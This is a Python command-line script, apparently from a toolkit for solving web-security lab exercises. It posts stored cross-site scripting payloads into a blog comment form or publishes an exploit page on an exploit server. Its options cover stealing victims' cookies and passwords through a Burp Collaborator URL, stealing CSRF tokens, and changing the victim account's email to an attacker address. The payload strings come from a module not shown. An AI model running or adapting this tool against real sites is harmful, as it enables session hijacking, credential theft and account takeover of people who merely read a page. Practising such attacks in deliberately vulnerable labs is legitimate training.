from __future__ import annotations

import argparse
import sys

from .. import comment
from ..client import base_parser
from ..exploit_server import collaborator, publish, root
from . import vectors


def _comment_payload(args: argparse.Namespace) -> str:
    if args.payload is not None:
        return args.payload
    collab = collaborator(args.collab) if args.collab else ""
    return vectors.comment_vector(args.vector, collab=collab, email=args.attacker_email)


def _exploit_body(args: argparse.Namespace) -> str:
    if args.body is not None:
        return args.body
    es = root(args.exploit) + "exploit"
    return vectors.steal_csrf_token(root(args.url), es, args.attacker_email)


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--sink", choices=["comment", "exploit"], default="comment")
    ap.add_argument("--vector", choices=["cookie", "password", "csrf", "steal-csrf-token"])
    ap.add_argument("--payload", metavar="MARKUP", help="raw comment payload (overrides --vector)")
    ap.add_argument("--body", metavar="HTML", help="raw exploit-server body (overrides --vector)")
    ap.add_argument("--collab", metavar="URL", help="Burp Collaborator URL (cookie/password vectors)")
    ap.add_argument("--attacker-email", default="test@test.com", help="email the victim account is changed to (csrf vectors)")
    ap.add_argument("--exploit", metavar="URL", help="exploit-server URL (--sink exploit)")
    # comment-form fields
    ap.add_argument("--path", default="/post?postId=1")
    ap.add_argument("--name", default="x")
    ap.add_argument("--email", default="x@x.net")
    ap.add_argument("--website", default="https://x.net")
    args = ap.parse_args()

    if args.sink == "exploit":
        if not args.exploit:
            sys.exit("--sink exploit needs --exploit <exploit-server-url>")
        url = publish(args.exploit, _exploit_body(args))
        print("exploit published & delivered:", url)
        return
    payload = _comment_payload(args)
    path = comment.post(args.url, payload, path=args.path, session=args.session,
                        name=args.name, email=args.email, website=args.website)
    print("comment posted to:", path)
    print("payload:")
    print(payload)


if __name__ == "__main__":
    main()
